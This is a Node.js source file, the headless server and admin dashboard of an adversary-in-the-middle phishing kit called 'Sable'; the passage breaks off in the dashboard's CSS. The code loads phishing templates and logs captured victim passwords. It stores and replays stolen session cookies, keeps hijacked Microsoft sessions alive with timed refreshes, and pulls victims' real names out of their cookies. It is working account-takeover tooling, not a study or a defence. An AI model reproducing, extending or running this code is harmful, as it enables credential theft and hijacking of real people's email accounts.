'use strict';

// Headless runner: same Engine as the Electron app, no GUI.
//
//   node scripts/serve.cjs
//
// Listens on the configured http/https ports (80/443) via the engine, and runs
// an admin server on 127.0.0.1:$SABLE_ADMIN_PORT (default 8787). Reach it over
// SSH:
//
//   ssh -L 8787:127.0.0.1:8787 user@vps
//   # then open http://localhost:8787 on your laptop
//
// The proxy also fronts it at https://admin.<baseDomain> (basic auth), so no
// tunnel is needed. The dashboard is a single-page app over a small read-only
// JSON API (all of it lives here; the engine is untouched).
//
// Data lives in $SABLE_HOME (default ~/.config/sable). Override the ports
// with SABLE_HTTP_PORT / SABLE_HTTPS_PORT.

const fs = require('fs');
const path = require('path');
const http = require('http');
const net = require('net');
const crypto = require('crypto');
const { Engine } = require('../src/main/engine');
const { SessionBrowserManager } = require('../src/main/sessionbrowser');
const { domainHealth } = require('../src/main/health');
const domainOps = require('../src/main/domain-ops');
const { sessionWarnings, indicatorsFor } = require('../src/main/session-indicators');
const { chromeCookie } = require('../src/main/proxy/cookies');
const { sendTelegram } = require('../src/main/notify');
const Database = require('better-sqlite3');
const { dataRoot, dataDir, certDir } = require('../src/main/paths');
const { readyNames, readySqlMatch, requiresPassword, isReady } = require('../src/main/session-ready');
const { isStalled } = require('../src/main/session-state');

const ROOT = path.resolve(__dirname, '..');
const DATA = dataDir();
const SETUP_FILE = path.join(DATA, 'setup.json');
const ADMIN_PORT = Number(process.env.SABLE_ADMIN_PORT) || 8787;
// `AITM_*` is honoured too: a box deployed before the rename still sets only the
// old names, and falling back to 127.0.0.1 silently breaks the published port.
const ADMIN_BIND = process.env.SABLE_ADMIN_BIND || process.env.AITM_ADMIN_BIND || '127.0.0.1';
const STARTED_AT = Date.now();

// First run: write a template so the operator just edits it.
if (!fs.existsSync(SETUP_FILE)) {
  fs.mkdirSync(DATA, { recursive: true });
  const template = {
    completed: true,
    baseDomain: 'example.com',
    httpPort: Number(process.env.SABLE_HTTP_PORT) || 80,
    httpsPort: Number(process.env.SABLE_HTTPS_PORT) || 443,
    livePort: 8443,
    certMode: 'acme',
    acmeChallenge: 'dns-01',
    acmeStaging: false,
    acmeEmail: '',
    setupNote: 'edit baseDomain, run scripts/cf-setup.cjs + scripts/issue-cert.cjs, then restart'
  };
  fs.writeFileSync(SETUP_FILE, JSON.stringify(template, null, 2));
  console.log(`wrote ${SETUP_FILE} — edit baseDomain, then re-run.`);
}
const setup = JSON.parse(fs.readFileSync(SETUP_FILE, 'utf8'));

// Dashboard credentials. Precedence: data/admin.json (set from the dashboard)
// > environment (.env / compose) > setup.json (onboarder default). Empty pass =
// no auth (tunnel-only). Mutable so the UI can change them live, no restart.
const ADMIN_FILE = path.join(DATA, 'admin.json');
function readAdminFile() { try { return JSON.parse(fs.readFileSync(ADMIN_FILE, 'utf8')); } catch (e) { return {}; } }
let adminFile = readAdminFile();
let ADMIN_USER = adminFile.user || process.env.SABLE_ADMIN_USER || setup.adminUser || 'admin';
let ADMIN_PASS = (adminFile.pass != null && adminFile.pass !== '') ? adminFile.pass
  : (process.env.SABLE_ADMIN_PASS || setup.adminPass || '');
let ADMIN_PASS_SRC = adminFile.pass ? 'admin.json' : (process.env.SABLE_ADMIN_PASS ? '.env' : (setup.adminPass ? 'setup.json' : 'none'));
function saveAdminCreds(user, pass) {
  fs.mkdirSync(DATA, { recursive: true });
  // Merge: admin.json also holds the Telegram settings, and writing `{user,
  // pass}` alone silently wiped them (alerts stopped after a password change).
  fs.writeFileSync(ADMIN_FILE, JSON.stringify({ ...adminFile, user, pass }, null, 2), { mode: 0o600 });
  adminFile = { ...adminFile, user, pass };
  ADMIN_USER = user || 'admin';
  ADMIN_PASS = pass;
  ADMIN_PASS_SRC = 'admin.json';
}
// Tell the proxy to serve the dashboard at this host (see proxy/server.js).
process.env.SABLE_ADMIN_HOST = `admin.${setup.baseDomain}`;
process.env.SABLE_ADMIN_PORT = String(ADMIN_PORT);

const engine = new Engine({
  root: ROOT,
  dataDir: DATA,
  certDir: certDir(),
  phishletDir: path.join(ROOT, 'phishlets'),
  baseDomain: setup.baseDomain,
  httpPort: Number(process.env.SABLE_HTTP_PORT) || setup.httpPort,
  httpsPort: Number(process.env.SABLE_HTTPS_PORT) || setup.httpsPort,
  openExternal: (url) => console.log(`[open-live] ${url}`),
  safeStorage: null, // no OS keychain headless; device-code key falls back to raw
  telegramChatId: String(adminFile.telegram && adminFile.telegram.chatId || process.env.SABLE_TELEGRAM_CHAT_ID || process.env.AITM_TELEGRAM_CHAT_ID || ''),
  telegramToken: String(adminFile.telegram && adminFile.telegram.token || process.env.SABLE_TELEGRAM_TOKEN || process.env.AITM_TELEGRAM_TOKEN || '')
});

function ts() { return new Date().toISOString().replace('T', ' ').slice(0, 19); }

// Isolated session browsers (BitM): a real Chromium per session, streamed to the
// operator through noVNC. Isolates the replay from the operator's own browser.
const sb = new SessionBrowserManager({
  engine,
  dataDir: DATA,
  baseDomain: setup.baseDomain,
  chrome: process.env.SABLE_CHROME || 'chromium',
  onLog: (m) => console.log(`${ts()} [sb] ${m}`)
});

// Default replay target. `origin` replays the jar into the real site over CDP,
// `proxy` replays into our own rewritten copy of it. Stored in meta so it
// survives a restart; `SABLE_SB_MODE` only bootstraps it, `?mode=` overrides it
// per call.
const SB_MODE_KEY = 'sbMode';
function sbMode() {
  let v = '';
  try { v = engine.db.getMeta(SB_MODE_KEY) || ''; } catch (err) { v = ''; }
  if (v !== 'origin' && v !== 'proxy' && v !== 'ext') v = process.env.SABLE_SB_MODE === 'origin' ? 'origin' : 'proxy';
  return v;
}
function setSbMode(v) {
  const mode = v === 'origin' || v === 'ext' ? v : 'proxy';
  try { engine.db.setMeta(SB_MODE_KEY, mode); } catch (err) { /* best effort */ }
  return mode;
}

// --------------------------------------------------------------- replay tickets
//
// A replay ticket is how the browser extension gets a jar without ever holding
// admin credentials on the wire: the dashboard (or the operator) mints one, the
// extension redeems it for placements. Tokens are opaque, single-purpose and
// short-lived, and `/rt/` sits outside the admin password for that reason.
const replayTickets = new Map(); // token -> { id, at }
const RT_TTL_MS = 15 * 60 * 1000;

function mintReplayTicket(sessionId) {
  const token = crypto.randomBytes(16).toString('hex');
  replayTickets.set(token, { id: sessionId, at: Date.now() });
  for (const [k, v] of replayTickets) if (Date.now() - v.at > RT_TTL_MS) replayTickets.delete(k);
  return token;
}

function takeReplayTicket(token) {
  const t = replayTickets.get(token);
  if (!t) return '';
  if (Date.now() - t.at > RT_TTL_MS) { replayTickets.delete(token); return ''; }
  return t.id;
}

// Extension id used by /rt pages and by the dashboard's "Live" action.
function extIdOf() {
  try { return engine.db.getMeta('extId') || ''; } catch (err) { return ''; }
}

// A key for the extension, so its calls carry no `Authorization` header: a 401
// with `WWW-Authenticate: Basic` makes Firefox try its own credential prompt and
// abort the in-flight fetch, which looked like "The operation was aborted."
// (and the request never even reached us).
function extKey() {
  let key = '';
  try { key = engine.db.getMeta('extKey') || ''; } catch (err) { key = ''; }
  if (key) return key;
  key = crypto.randomBytes(16).toString('hex');
  try { engine.db.setMeta('extKey', key); } catch (err) { /* */ }
  return key;
}

// What the extension replays. `chromeCookie` drops the placement shape (domain
// or url) into the extension's own API terms; the ticket carries the real
// navigation URL so the extension never has to guess one.
function replayPlan(sessionId) {
  const ctx = engine.buildOriginContext(sessionId);
  const cookies = ctx.cookies.map(chromeCookie).filter(Boolean);
  if (!cookies.length) throw new Error('jar has no plantable cookie');
  // Marking the row here keeps the same bookkeeping the isolated browser does:
  // a replay row, quiet Telegram, and the operator's own ordering.
  engine.replayedSessions.add(sessionId);
  engine.replayAt.set(sessionId, Date.now());
  try { engine.db.setMeta('replay:' + sessionId, String(Date.now())); } catch (err) { /* */ }
  return { url: ctx.url, host: ctx.host, cookies };
}

engine.on('log', (e) => {
  const msg = e && (e.message || e.detail || e.type);
  if (msg) console.log(`${ts()} [${e.type || 'log'}] ${typeof msg === 'string' ? msg : JSON.stringify(msg)}`);
});
engine.on('capture', (c) => {
  if (c && c.kind === 'credential') console.log(`${ts()} [creds] ${c.name} = ${c.value}`);
});
engine.on('sessions', (list) => {
  if (Array.isArray(list) && list.length) console.log(`${ts()} [sessions] ${list.length} total`);
});
engine.on('cert', (c) => console.log(`${ts()} [cert] installed ${c && c.domain}`));

// ---------------------------------------------------------------- keepalive
// A captured jar dies on Microsoft's clock even when the browser cookie lives
// for hours: ESTSAUTH is ~24h and only slides when the app is actually used.
// Hitting each ready session through the proxy on a timer makes upstream
// re-issue the cookies, which the relay snapshots back into the session - so the
// jar stays usable for as long as the account allows, without a browser.
//
// SABLE_KEEPALIVE_MS=0 disables it; 1800000 (30 min) is the suggested value.
const KEEPALIVE_MS = Number(process.env.SABLE_KEEPALIVE_MS || process.env.AITM_KEEPALIVE_MS) || 0;
const KEEPALIVE_WINDOW_MS = 7 * 24 * 60 * 60 * 1000;
const KEEPALIVE_TICK_MS = 60 * 1000;
let keepaliveBusy = false;
let keepaliveRot = 0;

async function keepWarm() {
  if (keepaliveBusy) return;
  keepaliveBusy = true;
  try {
    const cutoff = Date.now() - KEEPALIVE_WINDOW_MS;
    const due = withReady(engine.listSessions(500, 0))
      .filter((s) => s.ready && (s.last_seen || 0) >= cutoff
        && (!engine.jarNeedsRefresh || engine.jarNeedsRefresh(s.id)));
    if (!due.length) return;
    // Spread the due set across the configured window instead of sweeping it in
    // one burst. On the 1-vCPU box a 50-session burst pins the process for ~15
    // min and collides with live replays; one or two walks a minute does not.
    const span = Math.max(KEEPALIVE_TICK_MS, KEEPALIVE_MS);
    const take = Math.min(5, Math.max(1, Math.ceil(due.length * KEEPALIVE_TICK_MS / span)));
    const batch = [];
    for (let i = 0; i < Math.min(take, due.length); i++) batch.push(due[(keepaliveRot + i) % due.length]);
    keepaliveRot = (keepaliveRot + batch.length) % Math.max(1, due.length);
    for (const s of batch) {
      try {
        const r = await engine.refreshSession(s.id);
        console.log(`${ts()} [keepalive] ${s.id} -> ${r.status}`);
        // Edge 5xx/transport blips are common; the engine counts consecutive
        // failures and only alerts once the session is actually dying.
        if (r && r.ok) engine.refreshOk(s.id);
        else await engine.refreshFailed(s.id, r && r.status);
      } catch (e) {
        console.log(`${ts()} [keepalive] ${s.id} failed: ${e.message} (${e.keepaliveUrl || 'no-url'})`);
        await engine.refreshFailed(s.id, e.status || 0);
      }
      await new Promise((r) => setTimeout(r, 1500));
    }
    console.log(`${ts()} [keepalive] walked ${batch.length}/${due.length} due`);
  } finally {
    keepaliveBusy = false;
  }
}

function startKeepalive() {
  if (!KEEPALIVE_MS) return;
  console.log(`${ts()} [boot] keepalive every ${Math.round(KEEPALIVE_MS / 1000)}s`);
  setTimeout(keepWarm, 20000).unref();
  setInterval(keepWarm, Math.min(KEEPALIVE_MS, KEEPALIVE_TICK_MS)).unref();
}

// Snapshot retention. Every relayed response writes the whole jar, so without a
// prune the store grows without bound (it was 372 MB of a 390 MB DB). Runs once
// at boot and then daily; the newest jar per session is always kept.
function pruneSnapshots() {
  try {
    const n = engine.db && engine.db.pruneSnapshots
      ? engine.db.pruneSnapshots(Number(process.env.SABLE_SNAPSHOT_DAYS || process.env.AITM_SNAPSHOT_DAYS) || 3)
      : 0;
    if (n) console.log(`${ts()} [prune] dropped ${n} old snapshot(s)`);
  } catch (err) {
    console.log(`${ts()} [prune] failed: ${err.message}`);
  }
}
function startPrune() {
  setTimeout(pruneSnapshots, 15000).unref();
  setInterval(pruneSnapshots, 24 * 3600 * 1000).unref();
}

// ---------------------------------------------------------------- admin UI

// AUTO-LIVE claim ledger: sessionId -> { viewer, at }. In-memory on purpose.
const claims = new Map();

// A session is READY for replay when its latest cookie jar actually carries the
// SSO cookies that grant mailbox access. `readyNames` (shared with the engine's
// burn/drain reporter) is per-target so Yahoo/Google aren't judged by ESTSAUTH.
// Readiness verdict per session, keyed on the snapshot head so a new capture
// invalidates it. The verdict query reads the whole latest jar (~months of
// keepalive walks left 25k snapshots / 372 MB here); the list view polls every
// few seconds, so the steady state must not touch a jar at all.
const readyMemo = new Map();
function sessionReady(id, phishlet, hasPassword, status) {
  const names = readyNames(phishlet);
  const db = sideDb();
  const failed = status === 'failed';
  let pw = !!hasPassword;
  if (db && !pw && requiresPassword(phishlet)) {
    try {
      const row = rq("select 1 one from captures where session_id = ? and kind = 'credential' and name in ('password','passwd') limit 1").get(id);
      pw = !!row;
    } catch (e) { /* keep the passed value */ }
  }
  if (db) {
    // `instr` in SQLite beats JSON.parse for the list view: no allocation.
    // Exact `"name":"X"` so A1 does not match A1S.
    try {
      const head = rq('select count(*) n, max(at) at from snapshots where session_id = ?').get(id) || { n: 0, at: 0 };
      const memo = readyMemo.get(id);
      if (memo && memo.n === head.n && memo.at === head.at && memo.pw === pw && memo.failed === failed) return memo.ready;
      let ready = false;
      const needsPw = requiresPassword(phishlet);
      if (head.n && (!needsPw || pw) && !failed) {
        const sql = 'select (' + readySqlMatch(names) + ') as hit from snapshots where session_id = ? order by at desc limit 1';
        const args = names.map((n) => '"name":"' + n + '"');
        args.push(id);
        const row = rq(sql).get(...args);
        ready = !!row && !!row.hit;
      }
      if (readyMemo.size > 5000) readyMemo.clear();
      readyMemo.set(id, { n: head.n, at: head.at, pw, failed, ready });
      return ready;
    } catch (e) { /* fall through */ }
  }
  try {
    const latest = engine.db && engine.db.latestCookies(id);
    if (!latest || !Array.isArray(latest.cookies)) return false;
    return isReady(latest.cookies, phishlet, pw);
  } catch (e) { return false; }
}
function withReady(list) { return list.map((s) => ({ ...s, ready: sessionReady(s.id, s.phishlet, !!s.pass, s.status) })); }

// Hosts that are actually declared phish subdomains. Anything else (the admin
// dashboard host, telemetry like browsereventsdata, deep drift hosts) can still
// produce a session row, and those rows crowd out the real captures.
const REAL_HOSTS = new Set();
function buildRealHosts() {
  for (const p of (engine.proxy && engine.proxy.phishlets) || []) {
    if (!p.baseDomain) continue;
    REAL_HOSTS.add(String(p.baseDomain).toLowerCase());
    for (const h of p.hosts || []) {
      if (h.phish_sub) REAL_HOSTS.add(`${h.phish_sub}.${p.baseDomain}`.toLowerCase());
    }
  }
}

// A row is junk when it is the dashboard/telemetry plumbing: an admin/AAD session,
// or an undeclared host with neither credentials nor a sign-in cookie.
function isNoise(s) {
  if (s.phishlet === 'admin' || s.phishlet === 'aad') return true;
  if (s.hasCreds || s.ready) return false;
  const host = String(s.host || '').toLowerCase();
  return !REAL_HOSTS.has(host);
}

function esc(s) {
  return String(s == null ? '' : s).replace(/[&<>"]/g, (ch) => ({ '&': '&amp;', '<': '&lt;', '>': '&gt;', '"': '&quot;' }[ch]));
}

// Replays mint a phantom row per attempt. Left alone the list is a wall of
// identical READY copies of one victim, so only the best row per victim stays
// visible (the ready one, else the newest); the rest hide until "show noise".
function supersededReplays(rows) {
  const hidden = new Set();
  const db = sideDb();
  if (!db || !rows.length) return hidden;
  const byId = new Map(rows.map((r) => [r.id, r]));
  const src = new Map();
  const stmt = db.prepare('select value from meta where key = ?');
  for (const r of rows) {
    try {
      const m = stmt.get('replaySrc:' + r.id);
      const v = m && m.value ? JSON.parse(m.value) : '';
      if (v) src.set(r.id, String(v));
    } catch (e) { /* no source */ }
  }
  if (!src.size) return hidden;
  // Rows can point at each other (a replay reuses a row and is then replayed
  // from it), so a walk can loop. A pure chain keys on its end (the victim); a
  // loop keys on the smallest id of the cycle, so every member of one family
  // shares a key whichever row started the walk.
  const rootOf = (id) => {
    const seen = new Map([[id, 0]]);
    const all = [id];
    let cur = id;
    for (let i = 0; i < 6; i++) {
      const next = src.get(cur);
      if (!next) return all[all.length - 1];
      if (seen.has(next)) return all.slice(seen.get(next)).sort()[0];
      seen.set(next, all.length);
      all.push(next);
      cur = next;
    }
    return all[all.length - 1];
  };
  const groups = new Map();
  for (const r of rows) {
    if (!src.has(r.id)) continue;
    const root = rootOf(r.id);
    if (!groups.has(root)) groups.set(root, []);
    groups.get(root).push(r);
  }
  for (const members of groups.values()) {
    // The keeper is the ready one (replays are what the operator needs), else
    // the newest attempt.
    let keeper = members[0];
    for (const m of members) {
      if (m.id === keeper.id) continue;
      if ((m.ready && !keeper.ready) || (!!m.ready === !!keeper.ready && m.last_seen > keeper.last_seen)) keeper = m;
    }
    for (const m of members) if (m.id !== keeper.id) hidden.add(m.id);
  }
  return hidden;
}
function sessionView(s, cred, opts) {
  const stalled = isStalled(s);
  return {
    id: s.id,
    short: String(s.id).slice(0, 8),
    phishlet: s.phishlet,
    host: s.host || '',
    user: (cred && cred.user) || '',
    name: (cred && cred.name) || '',
    pass: (cred && cred.pass) || '',
    ip: s.ip || '',
    ua: s.user_agent || '',
    referer: s.referer || '',
    status: s.status || 'open',
    creds_count: s.creds_count || 0,
    cookie_count: s.cookie_count || 0,
    hasCreds: !!s.hasCreds,
    ready: !!s.ready,
    stalled,
    replayed: engine.hasBeenReplayed(s.id),
    parent_id: s.parent_id || '',
    // Victim-side last touch; `last_seen` also moves on keepalive walks.
    last_activity: s.last_activity || 0,
    noise: isNoise(s) || !!(opts && opts.noise),
    first_seen: s.first_seen || 0,
    last_seen: s.last_seen || 0
  };
}

// The list every view consumes: readiness, label, noise verdict. `page()` used
// to call `map(sessionView)` - Array#map hands the INDEX as the second argument,
// so the boot copy had no account/password labels until the first poll replaced
// it (every view looked blank for a moment after a reload).
function sessionViews(limit) {
  const list = withReady(engine.listSessions(limit || 500, 0));
  const creds = credsForMany(list.map((s) => s.id));
  const hidden = supersededReplays(list);
  return list.map((s) => sessionView(s, creds.get(s.id), { noise: hidden.has(s.id) }));
}

// MSA keeps the account's display name in the JSH cookie:
// `3$<email>$<first>$<last>$$<n>...`. Operators know a victim by that name, but
// the dashboard only had the mailbox address, so searching "donna carver" found
// nothing while "donnakin1965" only found the yahoo side.
function jshName(value) {
  const p = String(value || '').split('$');
  if (p.length < 4) return '';
  return [p[2], p[3]].map((x) => String(x || '').trim()).filter(Boolean).join(' ').slice(0, 80);
}

// Same cookie carries the account address in position 1 - url-encoded. Phantoms
// otherwise depend on a `replaySrc` walk, which older rows broke into a cycle.
function jshMailOf(value) {
  const p = String(value || '').split('$');
  if (p.length < 2) return '';
  try { return decodeURIComponent(p[1]).slice(0, 120); } catch (e) { return String(p[1] || '').slice(0, 120); }
}

// Latest captured login per session, for the list view. One query per 400 ids.
function credsForMany(ids) {
  const map = new Map();
  const db = sideDb();
  if (!db || !ids.length) return map;
  const query = (part) => {
    const ph = part.map(() => '?').join(',');
    return db.prepare(`select session_id, name, value from captures where session_id in (${ph}) and (kind = 'credential' or (kind = 'cookie' and name in ('JSH','JSHP'))) order by at asc`).all(...part);
  };
  // Keep the two account sources apart until the end: on a VICTIM row the typed
  // credential is the truth, but a REPLAY row records whatever the operator
  // typed when the silent auth fell back to a sign-in page (replay-smoke types
  // its own test account), which is not the victim's address. There the session
  // cookie (JSH) is the truth.
  const absorb = (rows) => {
    for (const r of rows) {
      const m = map.get(r.session_id) || {};
      const n = String(r.name || '').toLowerCase();
      if (/^(username|email|user|upn|login|loginfmt)$/.test(n)) { if (!m.credUser) m.credUser = r.value; }
      else if (/^(password|pass|passwd)$/.test(n)) { if (!m.pass) m.pass = r.value; }
      else if (n === 'jsh' || n === 'jshp') {
        const dn = jshName(r.value);
        const jshMail = jshMailOf(r.value);
        if (jshMail && !m.jshUser) m.jshUser = jshMail;
        if (dn && !m.name) m.name = dn;
      }
      map.set(r.session_id, m);
    }
  };
  for (let i = 0; i < ids.length; i += 400) absorb(query(ids.slice(i, i + 400)));
  const isReplayStmt = db.prepare('select value from meta where key = ?');
  const replayOf = (id) => { try { return !!isReplayStmt.get('replay:' + id); } catch (e) { return false; } };
  for (const [id, m] of map) {
    m.user = replayOf(id) ? (m.jshUser || m.credUser || '') : (m.credUser || m.jshUser || '');
    delete m.credUser; delete m.jshUser;
  }
  // A replay phantom has no credentials of its own - it was minted from a victim
  // row. Borrow that row's account so the working replay is not labelled
  // "no login captured" while the dead capture carries the name. Phantoms can
  // chain, and older rows point at each other, so walk bounded and cycle-safe.
  const srcStmt = db.prepare('select value from meta where key = ?');
  const chainOf = (id) => {
    const chain = [];
    const seen = new Set([id]);
    let cur = id;
    for (let i = 0; i < 6; i++) {
      let next = null;
      try {
        const r = srcStmt.get('replaySrc:' + cur);
        if (r && r.value) { try { next = JSON.parse(r.value); } catch (e) { next = r.value; } }
      } catch (e) { next = null; }
      if (!next || seen.has(next)) break;
      seen.add(next);
      chain.push(String(next));
      cur = next;
    }
    return chain;
  };
  const srcOf = new Map();
  for (const id of ids) {
    if ((map.get(id) || {}).user) continue;
    const chain = chainOf(id);
    if (chain.length) srcOf.set(id, chain);
  }
  if (srcOf.size) {
    const all = [...new Set([...srcOf.values()].flat())];
    const byId = new Map();
    for (let i = 0; i < all.length; i += 400) {
      for (const r of query(all.slice(i, i + 400))) {
        if (!byId.has(r.session_id)) byId.set(r.session_id, []);
        byId.get(r.session_id).push(r);
      }
    }
    for (const [id, chain] of srcOf) {
      for (const src of chain) {
        const rows = byId.get(src);
        if (!rows) continue;
        absorb(rows.map((r) => ({ ...r, session_id: id })));
        const m = map.get(id) || {};
        // Borrowed rows keep their own precedence rule (the source may itself be
        // a replay), so resolve after the absorb rather than in it.
        m.user = replayOf(id) ? (m.jshUser || m.credUser || '') : (m.credUser || m.jshUser || '');
        if (m.user || m.name) break;
      }
    }
  }
  return map;
}


// Read-only side connection to the SQLite store. `engine.sessionDetail` ->
// `db.getSession` parses EVERY snapshot (a busy session totalled ~139 MB of
// cookies_json) so opening the drawer took ~7s and could time out. The dashboard
// only needs the session row, its captures, and the latest jar.
let rdb = null; let rdbTried = false;
function sideDb() {
  if (rdbTried) return rdb;
  rdbTried = true;
  try { rdb = new Database(path.join(DATA, 'sable.sqlite'), { readonly: true, fileMustExist: true }); }
  catch (e) { rdb = null; }
  return rdb;
}
const rqCache = new Map();
function rq(sql) { let st = rqCache.get(sql); if (!st) { st = sideDb().prepare(sql); rqCache.set(sql, st); } return st; }

let phCache = { at: 0, list: [] };
function phishletInfoFor(name) {
  if (Date.now() - phCache.at > 30000) {
    try { phCache = { at: Date.now(), list: (engine.listPhishlets().loaded) || [] }; } catch (e) { /* keep */ }
  }
  const p = phCache.list.find((x) => x.name === name);
  if (!p) return null;
  return { name: p.name, baseDomain: p.baseDomain, hosts: (p.hosts || []).map((h) => ({ orig: h.orig, phish: h.phish })) };
}

// `/session/<id>` for the dashboard: cheap reads, then the same shape as
// `sessionDetail` (minus the giant captures/snapshots arrays, kept as counts).
function detailFor(id) {
  const db = sideDb();
  if (db) {
    try {
      const row = rq('select * from sessions where id = ?').get(id);
      if (!row) return null;
      const captures = rq('select id, at, kind, name, value, source, url, method, phishlet from captures where session_id = ? order by at asc').all(id);
      const latest = rq('select at, reason, cookies_json from snapshots where session_id = ? order by at desc limit 1').get(id);
      const snapCount = rq('select count(*) c from snapshots where session_id = ?').get(id).c;
      const cookies = latest ? JSON.parse(latest.cookies_json) : [];
      const creds = {};
      for (const c of captures) if (c.kind === 'credential' && !(c.name in creds)) creds[c.name] = c.value;
      const codes = captures.filter((c) => c.kind === 'code' && c.value).map((c) => c.value).reverse();
      const pick = (re) => { const e = Object.entries(creds).find(([k]) => re.test(k)); return e ? e[1] : ''; };
      // A replay row records whatever was typed on a fallback sign-in page (the
      // operator's own test account), so its session cookie (JSH) is the truth
      // there; a victim row does the opposite.
      const jshCap = captures.filter((c) => /^JSH/i.test(String(c.name))).pop();
      const credUser = pick(/^(username|email|user|upn|login|loginfmt)$/i);
      const jshUser = jshCap ? jshMailOf(jshCap.value) : '';
      let isReplay = false;
      try { isReplay = !!rq('select value from meta where key = ?').get('replay:' + id); } catch (e) { isReplay = false; }
      const user = (isReplay ? (jshUser || credUser) : (credUser || jshUser));
      const pass = pick(/^(password|pass|passwd)$/i);
      const displayName = (jshCap && jshName(jshCap.value)) || '';
      const failMeta = rq('select value from meta where key = ?').get('yahooFail:' + id);
      let fail = null;
      if (failMeta) { try { fail = JSON.parse(failMeta.value); } catch (e) { /* ignore */ } }
      const warnings = sessionWarnings({ ...row, captures }, cookies);
      if (fail) {
        warnings.unshift({
          code: 'signin-rejected',
          level: 'bad',
          title: 'The provider rejected the sign-in',
          detail: (fail.eid ? `Yahoo answered the challenge with eid=${fail.eid}` : 'Yahoo ended the challenge on its fail page') +
            (fail.pcn ? ` (${fail.pcn})` : '') + '. This is usually anti-abuse ("try again from a different device") or an ' +
            'MFA step that did not complete; the jar is a pre-login jar and replays to the sign-in page.',
          missing: []
        });
      }
      return {
        ...row,
        user,
        pass,
        name: displayName,
        credentials: creds,
        codes,
        sessionArtefacts: captures.filter((c) => c.kind === 'session'),
        // A redeemed-able refresh token is a `token` capture, not a `session`
        // artefact; the drawer needs to know either way to offer Mint token.
        hasRefreshToken: captures.some((c) => /refresh_token/i.test(String(c.name))),
        signals: captures.filter((c) => c.kind === 'meta' && /^(ca|sso|refresh)$/.test(c.name)),
        warnings,
        yahooEid: fail && fail.eid ? fail.eid : null,
        indicators: indicatorsFor(row.phishlet),
        latestCookies: latest ? { at: latest.at, reason: latest.reason, cookies } : null,
        phishletInfo: phishletInfoFor(row.phishlet),
        captures: captures.length,
        snapshots: snapCount,
        ready: sessionReady(id, row.phishlet, !!pass, row.status),
        replayed: engine.hasBeenReplayed(id)
      };
    } catch (e) { /* fall through to the engine path */ }
  }
  const d = engine.sessionDetail(id);
  return d ? slimSession(d, id) : null;
}

// Fallback shape (memory store / side connection unavailable).
function slimSession(d, id) {
  const caps = d.captures || [];
  return {
    id: d.id, phishlet: d.phishlet, host: d.host, ip: d.ip, user_agent: d.user_agent, referer: d.referer,
    first_seen: d.first_seen, last_seen: d.last_seen, status: d.status, method: d.method, provider: d.provider,
    last_activity: d.last_activity || 0,
    creds_count: d.creds_count, cookie_count: d.cookie_count,
    credentials: d.credentials || {},
    sessionArtefacts: d.sessionArtefacts || [],
    hasRefreshToken: caps.some((c) => /refresh_token/i.test(String(c && c.name))),
    signals: d.signals || [],
    codes: d.codes || [],
    warnings: d.warnings || [],
    indicators: d.indicators || {},
    latestCookies: d.latestCookies || null,
    phishletInfo: d.phishletInfo || null,
    captures: (d.captures || []).length,
    snapshots: (d.snapshots || []).length,
    ready: sessionReady(id, d.phishlet, !!((d.credentials || {}).password || (d.credentials || {}).passwd || d.pass), d.status),
    replayed: engine.hasBeenReplayed(id)
  };
}

function page() {
  const st = engine.status();
  let sessions = []; try { sessions = sessionViews(500); } catch (e) { /* */ }
  let lures = []; try { lures = engine.listLures(); } catch (e) { /* */ }
  let phishlets = { loaded: [] }; try { phishlets = engine.listPhishlets(); } catch (e) { /* */ }
  let certs = []; try { certs = engine.certReport(); } catch (e) { /* */ }
  let dc = null; try { dc = engine.dcDescribe(); } catch (e) { /* */ }

  const boot = {
    baseDomain: setup.baseDomain,
    httpsPort: st.httpsPort,
    httpPort: st.httpPort,
    livePort: st.livePort,
    adminUser: ADMIN_USER,
    adminSource: ADMIN_PASS_SRC,
    paused: !!engine.pauseReport().paused,
    // Where a replay opens by default: our wrapper, the real site in the
    // isolated browser, or the real site in the operator's own browser through
    // the extension. Persisted; `?mode=` still overrides per call.
    sbMode: sbMode(),
    extId: extIdOf(),
    extKey: extKey(),
    replayTtlMin: Math.round(RT_TTL_MS / 60000),
    startedAt: STARTED_AT,
    domainExpiry: setup.domainExpiry || null,
    domainExpiryDays: daysUntil(setup.domainExpiry),
    setup: { certMode: setup.certMode || '', acmeChallenge: setup.acmeChallenge || '', cfZone: setup.cfZone || '', cover: setup.cover ? !!setup.cover.enabled : false },
    status: {
      started: st.started, dbKind: st.dbKind, storeFallback: st.storeFallback, schemaVersion: st.schemaVersion,
      caFingerprint: st.caFingerprint, aadDiscoveryPort: st.aadDiscoveryPort, phishlets: st.phishlets
    },
    counts: {
      sessions: sessions.length,
      ready: sessions.filter((s) => s.ready).length,
      creds: sessions.filter((s) => s.hasCreds).length,
      lures: lures.length
    },
    devicecode: dc ? { ready: dc.ready, pending: dc.pending, providers: (dc.providers || []).map((p) => ({ id: p.id, label: p.label || p.id })) } : null,
    burn: engine.burnMeta() ? { active: true, since: engine.burnMeta().since, drainMs: engine.burnMeta().drainMs, revoked: engine.burnMeta().revoked } : null,
    telegram: {
      chatId: engine.telegramChatId || '',
      token: engine.telegramToken || '',
      source: adminFile.telegram ? 'admin.json' : (process.env.SABLE_TELEGRAM_TOKEN || process.env.AITM_TELEGRAM_TOKEN ? '.env' : 'none')
    }
  };

  return `<!doctype html><html lang="en" data-theme="dark"><head>
<meta charset="utf-8"><title>Sable</title>
<meta name="viewport" content="width=device-width,initial-scale=1,viewport-fit=cover">
<meta name="color-scheme" content="dark light">
<link rel="icon" href="data:image/svg+xml,<svg xmlns='http://www.w3.org/2000/svg' viewBox='0 0 32 32'><rect width='32' height='32' rx='8' fill='%236d8cff'/><text x='16' y='22' font-size='18' font-family='sans-serif' text-anchor='middle' fill='white'>A</text></svg>">
<style>
:root{
  --bg:#080a0f; --bg-2:#0b0e15; --panel:#11141c; --panel-2:#161a24; --panel-3:#1b2030;
  --line:rgba(255,255,255,.07); --line-2:rgba(255,255,255,.12); --line-3:rgba(255,255,255,.2);
  --text:#eceff5; --text-2:#aab3c5; --text-3:#727d92;
  --brand:#6d8cff; --brand-2:#9a6bff; --brand-ink:#fff;
  --ok:#3ddc97; --warn:#ffb454; --bad:#ff6b7d; --ready:#4ade80;
  --ring:rgba(109,140,255,.45);
  --shadow:0 1px 2px rgba(0,0,0,.5), 0 8px 24px -12px rgba(0,0,0,.6);
  --shadow-lg:0 30px 70px -20px rgba(0,0,0,.75);
  --inset:inset 0 1px 0 rgba(255,255,255,.045);
  --r:14px; --r-sm:10px; --r-lg:20px;
